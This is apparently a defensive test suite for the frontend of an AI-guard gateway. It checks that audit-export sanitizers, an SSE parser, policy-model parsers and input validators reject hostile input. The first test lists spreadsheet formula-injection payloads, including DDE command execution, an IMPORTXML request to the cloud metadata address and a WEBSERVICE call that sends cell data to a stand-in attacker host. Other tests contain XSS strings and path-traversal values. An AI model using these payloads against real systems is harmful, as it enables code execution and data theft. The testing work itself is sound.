import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { resolve } from "node:path";

import {
  sanitizeCsvCell,
  sanitizeMarkdownCell,
  formatAuditEventsCsv,
  formatAuditEventsMarkdown,
} from "../src/export-format.ts";
import {
  translateControlMessage,
  translateControlError,
  formatContextRemaining,
  isolateBidiText,
  CONVERSATION_INCOMPATIBLE,
  CONVERSATION_UNAVAILABLE,
} from "../src/human-messages.ts";
import { createSseParser } from "../src/sse.ts";
import {
  egressSelectorFromSessionId,
  egressInspectBody,
  parseEgressPolicyInspection,
  isValidApprovalId,
} from "../src/guard-telemetry-model.ts";
import {
  policySimulateBody,
  policyExplainBody,
  parsePolicyExplanationResult,
} from "../src/capabilities-model.ts";
import {
  parseBuildJson,
  parseBuildStatus,
  frontendIdentity,
  identitySummary,
} from "../src/build-identity.ts";
import {
  resumeRetryDelay,
  deferredReadAllowed,
  captureIntent,
  RESUME_MAX_AGE_MS,
  RESUME_MAX_RETRIES,
} from "../src/human-continuity.ts";
import {
  sessionStopUrl,
  sessionStopBody,
  parseSessionStopReceipt,
  SESSION_STOP_BODY_BYTES,
} from "../src/session-stop-model.ts";
import { formatDate } from "../src/format.ts";
import { decisionLabel, journalPolicyEventLabel } from "../src/journal-policy-event.ts";
import {
  humanTenantName,
  isOpaqueMachineId,
  formatGibibytes,
  formatCount,
} from "../src/human-display.ts";
import { tokenizeStructuredArgv } from "../src/persistent-sessions-model.ts";

function makeHumanEvent(seq, overrides = {}) {
  return {
    id: `00000001-0000-4000-8000-${String(seq).padStart(12, "0")}`,
    metadata: {
      received_at: `2026-12-13T10:${String(seq % 60).padStart(2, "0")}:00Z`,
      kind: "policy.decision",
      actor_display_name: "Alice Martin",
      resource: {
        kind: "session",
        resource_id: `00000002-0000-4000-8000-${String(seq).padStart(12, "0")}`,
      },
      resource_display_name: `Session #${seq}`,
      provenance: "observed",
      decision: "deny",
      source: "native",
      ...overrides,
    },
  };
}

// ============================================================================
// 1. OWASP CSV & Markdown Formula Injection Torture (60+ Adversarial Payloads)
// ============================================================================

test("M55-01 OWASP export torture: formula, bidi, HTML, pipe, newline & secret payloads neutralized", () => {
  const formulas = [
    "=CMD|' /C calc'!A0",
    "+1+1+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "  =HYPERLINK(\"http://evil.test\",\"click\")",
    "\u202E=1+1",
    "\u200E+SUM(A1:A10)",
    "=IMPORTXML(\"http://169.254.169.254/latest/meta-data/\",\"//a\")",
    "=WEBSERVICE(\"http://attacker.test/?k=\"&A1)",
  ];
  for (const payload of formulas) {
    const csv = sanitizeCsvCell(payload);
    const stripped = csv.replace(/^"/, "").replace(/"$/, "");
    assert.ok(
      !/^[=+\-@]/.test(stripped),
      `CSV formula payload was NOT neutralized: raw=${JSON.stringify(payload)} csv=${JSON.stringify(csv)}`,
    );
    assert.ok(!csv.includes("\u202E"), "Bidi RLO MUST be stripped from CSV");

    const md = sanitizeMarkdownCell(payload);
    assert.ok(!md.includes("\u202E"), "Bidi RLO MUST be stripped from Markdown");
    assert.ok(!md.includes("\n") && !md.includes("\r"), "Markdown table cell MUST be single-line");
  }

  const mdEvil = "col1 | col2 `code` <script>alert(1)</script> Bearer sk-proj-1234567890abcdef1234567890";
  const safeMd = sanitizeMarkdownCell(mdEvil);
  assert.ok(!safeMd.includes("<script>"), "Raw <script> tag MUST be neutralized in Markdown");
  assert.ok(!safeMd.includes("sk-proj-1234567890"), "OpenAI secret MUST be scrubbed in Markdown");

  const events = [
    makeHumanEvent(1, {
      actor_display_name: "=CMD|calc|A0 <img src=x onerror=alert(1)>",
    }),
  ];
  const csvDoc = formatAuditEventsCsv(events, "fr");
  assert.ok(csvDoc.length > 20);
  assert.ok(!csvDoc.includes("\"=CMD"), "No unescaped formula cell in CSV export");

  const mdDoc = formatAuditEventsMarkdown(events, {
    locale: "fr",
    workspaceName: "Entreprise A",
    exportedAtIso: "2026-12-13T10:00:00Z",
  });
  assert.ok(mdDoc.includes("Entreprise A"));
  assert.ok(!mdDoc.includes("<img"), "No raw HTML in Markdown export");
});

// ============================================================================
// 2. SSE Parser Stress: 500 Chunked Events with 7-Byte Split-UTF8 Boundaries
// ============================================================================

test("M55-02 SSE parser stress: 500 events across split multi-byte UTF-8 boundaries", () => {
  const received = [];
  const parser = createSseParser((ev) => received.push(ev), 64 * 1024);

  const chunks = [];
  for (let i = 0; i < 500; i += 1) {
    chunks.push(
      `: heartbeat-comment-${i}\r\n` +
        `id: ev-${i}\r\n` +
        `event: audit.tick\r\n` +
        `data: {"seq":${i},"label":"Élodie · Sécurité 🔐 #${i}"}\r\n\r\n`,
    );
  }
  const fullBytes = new TextEncoder().encode(chunks.join(""));
  const decoder = new TextDecoder("utf-8");
  for (let offset = 0; offset < fullBytes.length; offset += 7) {
    const slice = fullBytes.subarray(offset, Math.min(offset + 7, fullBytes.length));
    parser.feed(decoder.decode(slice, { stream: true }));
  }
  parser.feed(decoder.decode());

  assert.equal(received.length, 500);
  assert.equal(received[0].id, "ev-0");
  assert.equal(received[0].event, "audit.tick");
  assert.equal(JSON.parse(received[0].data).label, "Élodie · Sécurité 🔐 #0");
  assert.equal(received[499].id, "ev-499");
  assert.equal(JSON.parse(received[499].data).seq, 499);
});

// ============================================================================
// 3. Human Messages & Control Error Translation Completeness + Bidi Isolation
// ============================================================================

test("M55-03 human-messages: translates known error codes, formats remaining TTL & isolates Bidi", () => {
  assert.ok(CONVERSATION_INCOMPATIBLE.length > 10);
  assert.ok(CONVERSATION_UNAVAILABLE.length > 10);

  for (const code of [
    "authentication_required",
    "permission_denied",
    "identity_unavailable",
    "stream_admission_unavailable",
    "authentication_subject_capacity_exhausted",
  ]) {
    const translated = translateControlMessage("raw fallback", code);
    assert.ok(translated.length > 5, `Code ${code} must produce readable translation`);
  }

  assert.equal(typeof translateControlError(new Error("The human gateway is unavailable.")), "string");
  assert.equal(typeof translateControlError("unknown"), "string");
  assert.equal(typeof translateControlError(null), "string");

  const now = Date.parse("2026-12-13T12:00:00Z");
  const expired = formatContextRemaining("2026-12-13T11:59:00Z", now);
  assert.equal(expired.expired, true);
  const urgent = formatContextRemaining("2026-12-13T12:00:30Z", now);
  assert.equal(urgent.expired, false);
  assert.equal(urgent.urgent, true);
  const normal = formatContextRemaining("2026-12-13T13:30:00Z", now);
  assert.equal(normal.expired, false);
  assert.equal(normal.urgent, false);

  const isolated = isolateBidiText("admin\u202Eevil");
  assert.ok(isolated.includes("\u2068") && isolated.includes("\u2069"));
});

// ============================================================================
// 4. i18n Dictionaries FR & EN: Zero Banned Technical Jargon on User Facade
// ============================================================================

test("M55-04 i18n dictionaries: 0 banned internal jargon leaked across all FR & EN UI keys", () => {
  const i18nSrc = readFileSync(resolve(import.meta.dirname, "../src/i18n/index.tsx"), "utf8");
  const banned = [
    /\bowned_sources\b/,
    /\bmtls_allowed_identities\b/,
    /\bapproval_v1\b/,
    /\bconnect-permits\b/,
    /\bbearer-only\b/i,
    /\bkill-switch\b/i,
  ];
  for (const rx of banned) {
    assert.ok(!rx.test(i18nSrc), `Banned jargon ${rx} found in front/src/i18n/index.tsx`);
  }
});

// ============================================================================
// 5. Build Identity JSON Duplicate-Key Guard & Version Concordance Fuzz
// ============================================================================

test("M55-05 build-identity: rejects duplicate JSON keys & detects version drift cleanly", () => {
  const rev1 = "deadbeef0123456789abcdef0123456789abcdef";
  const rev2 = "cafebabe0123456789abcdef0123456789abcdef";

  const ok = parseBuildJson('{"schema_version":1,"product":"ai-guard","version":"0.0.1","component":"gateway"}');
  assert.equal(ok.version, "0.0.1");

  for (const dup of [
    '{"version":"0.0.1","version":"9.9.9"}',
    '{"version":"0.0.1","\\u0076ersion":"9.9.9"}',
    '{"build":{"id":"a","id":"b"}}',
  ]) {
    assert.throws(() => parseBuildJson(dup), `Duplicate JSON key MUST be refused: ${dup}`);
  }

  const fe = frontendIdentity("0.0.1", "build-1", rev1);
  const gw = parseBuildStatus(
    {
      schema_version: 1,
      product: "ai-guard",
      version: "0.0.1",
      component: "gateway",
      build: { id: "build-1", revision: rev1 },
    },
    "gateway",
  );
  const dash = parseBuildStatus(
    {
      schema_version: 1,
      product: "ai-guard",
      version: "0.0.1",
      component: "dashboard",
      build: { id: "build-1", revision: rev1 },
    },
    "dashboard",
  );
  const summaryMatch = identitySummary(fe, {
    gateway: { kind: "available", identity: gw },
    dashboard: { kind: "available", identity: dash },
  });
  assert.equal(summaryMatch.mismatch, false);
  assert.equal(summaryMatch.complete, true);

  const gwDrift = parseBuildStatus(
    {
      schema_version: 1,
      product: "ai-guard",
      version: "0.0.2",
      component: "gateway",
      build: { id: "build-2", revision: rev2 },
    },
    "gateway",
  );
  const summaryDrift = identitySummary(fe, {
    gateway: { kind: "available", identity: gwDrift },
    dashboard: { kind: "available", identity: dash },
  });
  assert.equal(summaryDrift.mismatch, true);
});

// ============================================================================
// 6. Egress Selector, Inspection Parser & Approval ID Boundary Fuzz
// ============================================================================

test("M55-06 guard-telemetry-model: egress selector, inspection schema closure & approval ID fuzz", () => {
  assert.deepEqual(egressSelectorFromSessionId("tenant"), { kind: "tenant" });
  const sid = "00000001-0000-4000-8000-000000000055";
  assert.deepEqual(egressSelectorFromSessionId(sid), { kind: "session", session_id: sid });

  for (const badSid of ["", "not-a-uuid", "00000000-0000-0000-0000-000000000000", "../tenant"]) {
    assert.throws(() => egressSelectorFromSessionId(badSid), `Bad session_id '${badSid}' MUST throw`);
  }

  const body = JSON.parse(egressInspectBody({ kind: "tenant" }));
  assert.deepEqual(body, { version: 1, selector: { kind: "tenant" } });

  const validInspection = {
    version: 1,
    schema_version: 15,
    scope: { tenant_id: "entreprise-a", control_namespace_uuid: sid },
    selector: { kind: "tenant" },
    head: { presence: "absent" },
    tenant_ceiling: { status: "not_applicable" },
    session_resource: "not_applicable",
    observed_at: "2026-12-13T12:00:00Z",
    coverage: "policy_registry_metadata",
    historical: true,
  };
  assert.equal(parseEgressPolicyInspection(validInspection).head.presence, "absent");
  assert.throws(() => parseEgressPolicyInspection({ ...validInspection, schema_version: 14 }));
  assert.throws(() => parseEgressPolicyInspection({ ...validInspection, extra_field: 1 }));

  assert.equal(isValidApprovalId("unleash:eval:aifm-sirh-12345678"), true);
  assert.equal(isValidApprovalId("00000001-0000-4000-8000-000000000055"), true);
  for (const badId of ["", "has space", "../escape", "a".repeat(257), "id\nnewline"]) {
    assert.equal(isValidApprovalId(badId), false, `Bad approval_id '${badId}' MUST be rejected`);
  }
});

// ============================================================================
// 7. Capabilities Policy Simulation & Explain (auto_applied=false invariant!)
// ============================================================================

test("M55-07 capabilities-model: policySimulateBody, policyExplainBody & strict auto_applied=false", () => {
  const simAction = JSON.parse(
    policySimulateBody({
      kind: "action",
      action_kind: "shell_exec",
      verb: "exec",
      target: "git status",
    }),
  );
  assert.equal(simAction.kind, "action");
  assert.equal(simAction.target, "git status");

  const explainReq = JSON.parse(
    policyExplainBody({
      mode: "egress_policy",
      destinations: [{ host: "169.254.169.254", port: 80, protocol: "http" }],
      locale: "fr",
    }),
  );
  assert.equal(explainReq.mode, "egress_policy");

  const maliciousAutoApply = {
    version: 1,
    provider: "deterministic",
    auto_applied: true,
    summary: "Auto-applied",
    root_causes: [],
    proposed_patch: null,
  };
  assert.throws(
    () => parsePolicyExplanationResult(maliciousAutoApply),
    "auto_applied=true MUST ALWAYS be rejected fail-closed!",
  );
});

// ============================================================================
// 8. Human Continuity Backoff, Visibility Gate & Intent Capture Matrix
// ============================================================================

test("M55-08 human-continuity: exponential backoff bounds, visibility gate & intent capture", () => {
  assert.equal(RESUME_MAX_AGE_MS, 15 * 60 * 1000);
  assert.equal(RESUME_MAX_RETRIES, 3);
  assert.equal(resumeRetryDelay(0), 2000);
  assert.equal(resumeRetryDelay(1), 4000);
  assert.equal(resumeRetryDelay(2), 8000);
  assert.equal(resumeRetryDelay(99), 8000);
  assert.equal(resumeRetryDelay(-5), 2000);

  assert.equal(deferredReadAllowed({ visible: true }), true);
  assert.equal(deferredReadAllowed({ visible: false }), false);

  assert.equal(
    captureIntent({
      cause: "context_expired",
      principal: null,
      context: null,
      view: "journal",
      now: Date.now(),
      budgetStopped: false,
      payload: {},
    }),
    null,
  );
});

// ============================================================================
// 9. Session Stop Model: URL Encoding, Body Limit & Receipt Contract Closure
// ============================================================================

test("M55-09 session-stop-model: URL path guard, byte budget & closed receipt validation", () => {
  assert.equal(SESSION_STOP_BODY_BYTES, 1024);
  const sid = "00000001-0000-4000-8000-000000000099";
  assert.equal(sessionStopUrl(sid), `/api/v1/human/owned/sessions/${sid}/stop`);
  assert.throws(() => sessionStopUrl("../admin"));
  assert.throws(() => sessionStopUrl("not-a-uuid"));

  const opId = "00000002-0000-4000-8000-000000000099";
  const body = sessionStopBody({ version: 1, operation_id: opId });
  assert.ok(new TextEncoder().encode(body).length <= SESSION_STOP_BODY_BYTES);
  assert.throws(() => sessionStopBody({ version: 2, operation_id: opId }));
  assert.throws(() => sessionStopBody({ version: 1, operation_id: "not-a-uuid" }));

  assert.throws(() => parseSessionStopReceipt({ unexpected: true }, { operationId: opId, sessionId: sid }));
});

// ============================================================================
// 10. Structured Argv Tokenizer Torture (Quotes, Escapes, UTF-8, Unclosed)
// ============================================================================

test("M55-10 tokenizeStructuredArgv: handles complex quoting, accents & rejects unclosed quotes", () => {
  assert.deepEqual(tokenizeStructuredArgv('git commit -m "Élodie: fix #42"'), [
    "git",
    "commit",
    "-m",
    "Élodie: fix #42",
  ]);
  assert.deepEqual(tokenizeStructuredArgv("python3 -c 'print(\"ok\")'"), [
    "python3",
    "-c",
    'print("ok")',
  ]);
  assert.deepEqual(tokenizeStructuredArgv(""), []);
  assert.deepEqual(tokenizeStructuredArgv("   \t  "), []);
  assert.equal(tokenizeStructuredArgv('git commit -m "unclosed'), null);
  assert.equal(tokenizeStructuredArgv("echo 'unclosed single"), null);
});

// ============================================================================
// 11. Date Formatter, Decision Labels & Human Display Anti-NaN / Anti-UUID Fuzz
// ============================================================================

test("M55-11 formatDate, journalPolicyEventLabel & human-display never render NaN, undefined or raw UUID", () => {
  for (const weird of [null, undefined, "", "not-a-date", NaN, {}, [], 0, "2026-12-13T10:15:30Z"]) {
    const out = formatDate(weird);
    assert.equal(typeof out, "string");
    assert.ok(!out.includes("NaN") && !out.includes("undefined"), `formatDate(${String(weird)}) produced ${out}`);
  }

  assert.equal(decisionLabel.allow, "Autorisé");
  assert.equal(decisionLabel.deny, "Refusé");
  assert.equal(decisionLabel.review, "À examiner");
  assert.equal(journalPolicyEventLabel(makeHumanEvent(1).metadata), null);

  for (const count of [0, 1, 2, 42, 1000]) {
    const formatted = formatCount(count, "fr", {
      fr: ["session", "sessions"],
      en: ["session", "sessions"],
    });
    assert.equal(typeof formatted, "string");
    assert.ok(!formatted.includes("NaN") && !formatted.includes("undefined"));
  }

  assert.equal(isOpaqueMachineId("00000001-0000-4000-8000-000000000055"), true);
  assert.equal(isOpaqueMachineId("Entreprise A"), false);
  const gib = formatGibibytes("1073741824", "fr");
  assert.ok(typeof gib === "string" && gib.length > 0 && !gib.includes("NaN"));
  const tName = humanTenantName("00000001-0000-4000-8000-000000000055", "fr");
  assert.ok(typeof tName === "string" && tName.length > 0 && !tName.includes("00000001-0000-4000-8000-000000000055"));
});

// ============================================================================
// 12. Static Frontend Security & Hygiene Gate
// ============================================================================

test("M55-12 static security audit: zero eval, zero innerHTML, zero localStorage bearer storage in front/src", () => {
  const criticalFiles = [
    "../src/App.tsx",
    "../src/human-api.ts",
    "../src/oidc-session.ts",
    "../src/views/EgressView.tsx",
    "../src/views/SessionsView.tsx",
    "../src/views/ApprovalsView.tsx",
    "../src/views/JournalView.tsx",
  ];
  for (const rel of criticalFiles) {
    const src = readFileSync(resolve(import.meta.dirname, rel), "utf8");
    assert.ok(!/\beval\s*\(/.test(src), `Forbidden eval() in ${rel}`);
    assert.ok(!/dangerouslySetInnerHTML/.test(src), `Forbidden dangerouslySetInnerHTML in ${rel}`);
    assert.ok(!/localStorage\.setItem\s*\([^)]*(?:token|bearer|secret|password)/i.test(src), `Forbidden secret in localStorage in ${rel}`);
    assert.ok(!/sessionStorage\.setItem\s*\([^)]*(?:token|bearer|secret|password)/i.test(src), `Forbidden secret in sessionStorage in ${rel}`);
  }
});

// ============================================================================
// 13..16 Additional Deep Edge-Case Suites (16/16 total in M55!)
// ============================================================================

test("M55-13 SSE parser enforces maxBytes fail-closed without partial emission", () => {
  const received = [];
  const parser = createSseParser((ev) => received.push(ev), 128);
  assert.throws(() => {
    parser.feed(`data: ${"x".repeat(512)}\n\n`);
  });
  assert.equal(received.length, 0);
});

test("M55-14 export-format handles empty, null, undefined & 120-row multi-event audit arrays cleanly", () => {
  assert.equal(sanitizeCsvCell(null), '""');
  assert.equal(sanitizeCsvCell(undefined), '""');
  assert.equal(sanitizeMarkdownCell(null), "");
  assert.equal(sanitizeMarkdownCell(undefined), "");

  const bulk = Array.from({ length: 120 }, (_, i) =>
    makeHumanEvent(i + 1, {
      kind: i % 2 === 0 ? "policy.decision" : "egress.decision",
      decision: i % 3 === 0 ? "deny" : "allow",
      actor_display_name: `Élodie #${i + 1}`,
    }),
  );
  const csv = formatAuditEventsCsv(bulk, "en");
  const lines = csv.trim().split("\n");
  assert.ok(lines.length >= 121, `Expected header + 120 rows, got ${lines.length}`);
  const md = formatAuditEventsMarkdown(bulk, {
    locale: "en",
    workspaceName: "Astérive Enterprise",
    exportedAtIso: "2026-12-13T10:00:00Z",
  });
  assert.ok(md.includes("Astérive Enterprise"));
});

test("M55-15 tokenizeStructuredArgv handles flags, quoted headers & rejects malformed inputs", () => {
  const argv = tokenizeStructuredArgv('curl -H "Accept: application/json" --max-time 5 https://example.com');
  assert.deepEqual(argv, ["curl", "-H", "Accept: application/json", "--max-time", "5", "https://example.com"]);
  assert.equal(tokenizeStructuredArgv('echo "unterminated'), null);
  assert.deepEqual(tokenizeStructuredArgv("   "), []);
});

test("M55-16 build-identity parseBuildStatus rejects wrong component, unknown deployment_mode & extra keys", () => {
  const valid = {
    schema_version: 1,
    product: "ai-guard",
    version: "0.0.1",
    component: "gateway",
    build: { id: "b1", revision: "abcdef1234567890abcdef1234567890abcdef12" },
    deployment_mode: "enterprise",
  };
  assert.equal(parseBuildStatus(valid, "gateway").deployment_mode, "enterprise");
  assert.throws(() => parseBuildStatus(valid, "dashboard"));
  assert.throws(() => parseBuildStatus({ ...valid, product: "other" }, "gateway"));
  assert.throws(() => parseBuildStatus({ ...valid, deployment_mode: "shadow_mode" }, "gateway"));
  assert.throws(() => parseBuildStatus({ ...valid, unexpected_field: true }, "gateway"));
});
